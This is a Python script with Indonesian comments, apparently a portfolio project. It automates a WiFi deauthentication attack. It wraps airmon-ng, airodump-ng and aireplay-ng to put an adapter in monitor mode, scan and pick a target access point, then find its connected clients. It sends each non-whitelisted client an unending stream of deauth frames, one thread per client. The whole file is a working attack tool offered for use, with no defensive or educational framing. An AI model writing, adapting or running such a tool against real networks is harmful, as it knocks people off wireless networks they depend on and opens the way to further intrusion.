import csv
import os
import re
import shutil
import subprocess
import threading
import time
import unicodedata
from datetime import datetime

# ==========================================================
#  KONSTANTA & REGEX
# ==========================================================
MAC_PATTERN    = re.compile(r"(?:[0-9a-fA-F]{2}[:-]){5}[0-9a-fA-F]{2}")
WLAN_PATTERN   = re.compile(r"^\s*(wlan\d+)", re.MULTILINE)
IW_DEV_PATTERN = re.compile(r"Interface\s+(wlan\d+)")
MON_PATTERN    = re.compile(r"(wlan\d+mon|mon\d+)")

BAND_OPTIONS = [
    ("bg",  "2.4 GHz (band b/g)"),
    ("a",   "5 GHz (band a)"),
    ("abg", "2.4 GHz + 5 GHz (band a/b/g) - lebih lambat"),
]

DEVNULL = subprocess.DEVNULL


# ==========================================================
#  HELPER: TABEL RAPI (lebar kolom otomatis)
# ==========================================================
def disp_width(text):
    """Lebar tampilan teks di terminal (karakter CJK/emoji dihitung 2)."""
    width = 0
    for ch in str(text):
        if unicodedata.combining(ch):
            continue
        width += 2 if unicodedata.east_asian_width(ch) in ("W", "F") else 1
    return width


def truncate(text, max_width):
    """Potong teks sesuai lebar tampilan, beri elipsis bila kepanjangan."""
    text = str(text)
    if disp_width(text) <= max_width:
        return text
    out, width, limit = [], 0, max_width - 1
    for ch in text:
        w = 2 if unicodedata.east_asian_width(ch) in ("W", "F") else 1
        if width + w > limit:
            break
        out.append(ch)
        width += w
    return "".join(out) + "…"


def pad(text, width, align="left"):
    text = str(text)
    fill = " " * max(0, width - disp_width(text))
    return fill + text if align == "right" else text + fill


def print_table(headers, rows, aligns=None, max_widths=None):
    """Cetak tabel dengan border ASCII yang selalu sejajar."""
    aligns     = aligns or ["left"] * len(headers)
    max_widths = max_widths or [None] * len(headers)

    prepared = []
    for row in rows:
        cells = []
        for i, cell in enumerate(row):
            cell = str(cell)
            if max_widths[i]:
                cell = truncate(cell, max_widths[i])
            cells.append(cell)
        prepared.append(cells)

    widths = []
    for i, header in enumerate(headers):
        width = max([disp_width(header)] + [disp_width(r[i]) for r in prepared])
        if max_widths[i]:
            width = min(width, max_widths[i])
        widths.append(width)

    line = "+" + "+".join("-" * (w + 2) for w in widths) + "+"
    print(line)
    print("| " + " | ".join(pad(h, widths[i], aligns[i])
                            for i, h in enumerate(headers)) + " |")
    print(line)
    for row in prepared:
        print("| " + " | ".join(pad(row[i], widths[i], aligns[i])
                                for i in range(len(headers))) + " |")
    print(line)


def print_section(title):
    print(f"\n=== {title} ===")


def clear_screen():
    subprocess.call("clear", shell=True)


# ==========================================================
#  SISTEM
# ==========================================================
def require_sudo():
    if "SUDO_UID" not in os.environ:
        print("Jalankan program ini dengan sudo.")
        raise SystemExit(1)


def backup_csv():
    files = [f for f in os.listdir() if f.endswith(".csv")]
    if not files:
        return
    backup_dir = os.path.join(os.getcwd(), "backup")
    os.makedirs(backup_dir, exist_ok=True)
    stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
    for f in files:
        shutil.move(f, os.path.join(backup_dir, f"{stamp}-{f}"))
        print(f"[backup] {f} -> backup/{stamp}-{f}")


def kill_process(name):
    subprocess.run(["sudo", "pkill", "-f", name], stdout=DEVNULL, stderr=DEVNULL)


def cleanup():
    """Matikan proses capture/deauth saja.

    CATATAN: interface TIDAK dikembalikan ke managed mode dan NetworkManager
    tidak direstart. Kembalikan manual bila perlu:
        sudo airmon-ng stop <iface>mon
        sudo systemctl restart NetworkManager
    """
    kill_process("aireplay-ng")
    kill_process("airodump-ng")


def choose(prompt, options):
    while True:
        for i, opt in enumerate(options):
            print(f"  {i} - {opt}")
        raw = input(prompt).strip()
        if raw.isdigit() and int(raw) < len(options):
            return int(raw)
        print("Pilihan tidak valid, silakan coba lagi.\n")


# ==========================================================
#  INTERFACE
# ==========================================================
def find_interfaces():
    out = subprocess.run(["iwconfig"], capture_output=True, text=True).stdout
    ifaces = WLAN_PATTERN.findall(out)
    if not ifaces:
        out = subprocess.run(["iw", "dev"], capture_output=True, text=True).stdout
        ifaces = IW_DEV_PATTERN.findall(out)
    return ifaces


def put_in_monitor_mode(iface):
    print("Mematikan proses yang berpotensi bentrok...")
    subprocess.run(["sudo", "airmon-ng", "check", "kill"],
                   stdout=DEVNULL, stderr=DEVNULL)

    print("Mengaktifkan monitor mode...")
    result = subprocess.run(["sudo", "airmon-ng", "start", iface],
                            capture_output=True, text=True)
    match = MON_PATTERN.search(result.stdout)
    return match.group(1) if match else iface + "mon"


# ==========================================================
#  WHITELIST MAC
# ==========================================================
def ask_whitelist():
    print_section("WHITELIST MAC")
    print("Masukkan MAC yang tidak ingin di-kick (mis. HP/AP sendiri).")
    print("Dipisah koma, contoh: 00:11:22:33:44:55,AA:BB:CC:DD:EE:FF")
    raw = input("Whitelist (Enter untuk kosong): ").strip()

    if not raw:
        print("Whitelist kosong -> semua klien akan di-deauth.")
        return set()

    found = MAC_PATTERN.findall(raw)
    whitelist = {m.upper().replace("-", ":") for m in found}
    invalid = [m.strip() for m in raw.split(",")
               if m.strip() and MAC_PATTERN.fullmatch(m.strip()) is None]

    if invalid:
        print(f"[peringatan] Format MAC tidak valid, diabaikan: {', '.join(invalid)}")

    if whitelist:
        print(f"\nWhitelist tersimpan ({len(whitelist)} MAC):")
        print_table(["#", "MAC Address"],
                    [(i, mac) for i, mac in enumerate(sorted(whitelist))],
                    aligns=["right", "left"])
    else:
        print("Tidak ada MAC valid -> whitelist kosong.")
    return whitelist


# ==========================================================
#  SCAN ACCESS POINT
# ==========================================================
def read_networks_from_csv(csv_path):
    networks = []
    with open(csv_path, newline="", errors="replace") as fh:
        for row in csv.reader(fh):
            if not row:
                continue
            first = row[0].strip()
            if first.startswith("Station MAC"):
                break
            if len(row) < 14 or not MAC_PATTERN.fullmatch(first):
                continue
            networks.append({
                "BSSID":   first.upper(),
                "channel": row[3].strip() or "-",
                "Privacy": row[5].strip() or "OPEN",
                "Power":   row[8].strip() or "-",
                "ESSID":   row[13].strip() or "<hidden>",
            })
    return networks


def print_network_table(networks):
    headers = ["No", "BSSID", "Ch", "PWR", "ENC", "ESSID"]
    rows = [
        (i, net["BSSID"], net["channel"], net["Power"], net["Privacy"], net["ESSID"])
        for i, net in enumerate(networks)
    ]
    print_table(
        headers, rows,
        aligns=["right", "left", "right", "right", "left", "left"],
        max_widths=[len(str(max(len(rows) - 1, 0))), 17, 4, 4, 12, 34],
    )


def scan_access_points(mon_iface, band):
    proc = subprocess.Popen(
        ["sudo", "airodump-ng", "--band", band, "-w", "file",
         "--write-interval", "1", "--output-format", "csv", mon_iface],
        stdout=DEVNULL, stderr=DEVNULL)

    seen = {}
    try:
        while True:
            clear_screen()
            for fname in os.listdir():
                if fname.endswith(".csv"):
                    for net in read_networks_from_csv(fname):
                        seen[net["BSSID"]] = net

            print(f"Scanning band '{band}' - tekan Ctrl+C untuk memilih target.")
            print(f"Access point terdeteksi: {len(seen)}\n")
            if seen:
                print_network_table(list(seen.values()))
            else:
                print("(menunggu access point...)")
            time.sleep(1)
    except KeyboardInterrupt:
        print("\nScan dihentikan.")
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()
        kill_process("airodump-ng")   # bersihkan sisa proses sudo

    if not seen:
        print("Tidak ada AP yang ditemukan.")
        raise SystemExit(1)

    nets = list(seen.values())
    idx = choose("\nPilih nomor AP target: ",
                 [f"{n['BSSID']}  ch {n['channel']}  {n['ESSID']}" for n in nets])
    return nets[idx]


# ==========================================================
#  SCAN KLIEN & DEAUTH
# ==========================================================
def start_client_capture(mon_iface, bssid, channel):
    return subprocess.Popen(
        ["sudo", "airodump-ng", "--bssid", bssid, "--channel", channel,
         "-w", "clients", "--write-interval", "1",
         "--output-format", "csv", mon_iface],
        stdout=DEVNULL, stderr=DEVNULL)


def read_clients_from_csv():
    macs = set()
    for fname in os.listdir():
        if not (fname.startswith("clients") and fname.endswith(".csv")):
            continue
        with open(fname, newline="", errors="replace") as fh:
            in_client_section = False
            for row in csv.reader(fh):
                if not row:
                    continue
                first = row[0].strip()
                if first.startswith("Station MAC"):
                    in_client_section = True
                    continue
                if in_client_section and MAC_PATTERN.fullmatch(first):
                    macs.add(first.upper())
    return macs


def send_deauth(bssid, client_mac, mon_iface):
    subprocess.run(
        ["sudo", "aireplay-ng", "--deauth", "0",
         "-a", bssid, "-c", client_mac, mon_iface],
        stdout=DEVNULL, stderr=DEVNULL)


def print_client_table(clients, whitelist, already):
    headers = ["No", "Station MAC", "Status"]
    rows = []
    for i, mac in enumerate(sorted(clients), start=1):
        if mac in whitelist:
            status = "WHITELIST - dilewati"
        elif mac in already:
            status = "deauth berjalan"
        else:
            status = "deauth dikirim"
        rows.append((i, mac, status))
    print_table(headers, rows,
                aligns=["right", "left", "left"],
                max_widths=[len(str(max(len(rows), 1))), 17, 22])


# ==========================================================
#  MAIN
# ==========================================================
def main():
    print(r"""
  /$$$$$$                                          /$$       /$$           /$$$$$$$
 /$$__  $$                                        | $$      | $$          | $$__  $$
| $$  \ $$  /$$$$$$   /$$$$$$  /$$$$$$$   /$$$$$$ | $$  /$$$$$$$ /$$   /$$| $$  \ $$
| $$$$$$$$ /$$__  $$ /$$__  $$| $$__  $$ |____  $$| $$ /$$__  $$| $$  | $$| $$$$$$$/
| $$__  $$| $$  \__/| $$$$$$$$| $$  \ $$  /$$$$$$$| $$| $$  | $$| $$  | $$| $$____/
| $$  | $$| $$      | $$_____/| $$  | $$ /$$__  $$| $$| $$  | $$| $$  | $$| $$
| $$  | $$| $$      |  $$$$$$$| $$  | $$|  $$$$$$$| $$|  $$$$$$$|  $$$$$$$| $$
|__/  |__/|__/       \_______/|__/  |__/ \_______/|__/ \_______/ \____  $$|__/
                                                                 /$$  | $$
                                                                |  $$$$$$/
                                                                 \______/
""")
    print("\n***************************************************************")
    print("* Copyright of ArenaldyP, 2026                                *")
    print("* https://arenaldyp.github.io/Portofolio/                     *")
    print("* https://www.linkedin.com/in/ahmadrenaldypriono/             *")
    print("***************************************************************")

    require_sudo()
    backup_csv()

    # ---------- 1. Pilih interface ----------
    interfaces = find_interfaces()
    if not interfaces:
        print("Tidak ada WiFi adapter. Sambungkan adapter lalu coba lagi.")
        raise SystemExit(1)

    print_section("WIFI INTERFACE")
    print_table(["#", "Interface"],
                [(i, iface) for i, iface in enumerate(interfaces)],
                aligns=["right", "left"])
    iface_idx = choose("Pilih interface untuk attack: ", ["" for _ in interfaces])
    base_iface = interfaces[iface_idx]

    # ---------- 2. Pilih band ----------
    print_section("PILIH BAND")
    print_table(["#", "Band", "Kode"],
                [(i, label, code) for i, (code, label) in enumerate(BAND_OPTIONS)],
                aligns=["right", "left", "left"])
    band_idx = choose("Pilih band: ", ["" for _ in BAND_OPTIONS])
    band = BAND_OPTIONS[band_idx][0]

    # ---------- 3. Monitor mode ----------
    mon_iface = put_in_monitor_mode(base_iface)
    print(f"Interface monitor: {mon_iface}")

    # ---------- 4. Whitelist ----------
    whitelist = ask_whitelist()

    try:
        # ---------- 5. Scan & pilih AP ----------
        target = scan_access_points(mon_iface, band)
        hackbssid   = target["BSSID"]
        hackchannel = target["channel"]

        print_section("TARGET TERPILIH")
        print_table(["BSSID", "Ch", "ENC", "PWR", "ESSID"],
                    [(hackbssid, hackchannel, target["Privacy"],
                      target["Power"], target["ESSID"])],
                    aligns=["left", "right", "left", "right", "left"],
                    max_widths=[17, 4, 12, 4, 34])

        # ---------- 6. Pindah channel sesuai target ----------
        subprocess.run(["sudo", "airmon-ng", "start", mon_iface, hackchannel],
                       stdout=DEVNULL, stderr=DEVNULL)

        # ---------- 7. Scan klien & deauth per-klien ----------
        clients_proc = start_client_capture(mon_iface, hackbssid, hackchannel)
        already = set()

        try:
            while True:
                clear_screen()
                clients = read_clients_from_csv()

                print_section("DEAUTH MONITOR")
                print_table(["BSSID", "Ch", "Band", "Whitelist"],
                            [(hackbssid, hackchannel, band, f"{len(whitelist)} MAC")],
                            aligns=["left", "right", "left", "left"])

                print(f"\nKlien terdeteksi: {len(clients)}")
                if clients:
                    print_client_table(clients, whitelist, already)
                else:
                    print("(menunggu klien terdeteksi...)")

                for mac in sorted(clients):
                    if mac in whitelist or mac in already:
                        continue
                    already.add(mac)
                    threading.Thread(
                        target=send_deauth,
                        args=(hackbssid, mac, mon_iface),
                        daemon=True).start()

                time.sleep(2)
        except KeyboardInterrupt:
            print("\nDeauth dihentikan.")
        finally:
            clients_proc.terminate()
            try:
                clients_proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                clients_proc.kill()

    finally:
        cleanup()
        print("\nSelesai. Adapter TETAP dalam monitor mode.")
        print(f"Untuk mengembalikan manual: sudo airmon-ng stop {mon_iface}")


if __name__ == "__main__":
    main()
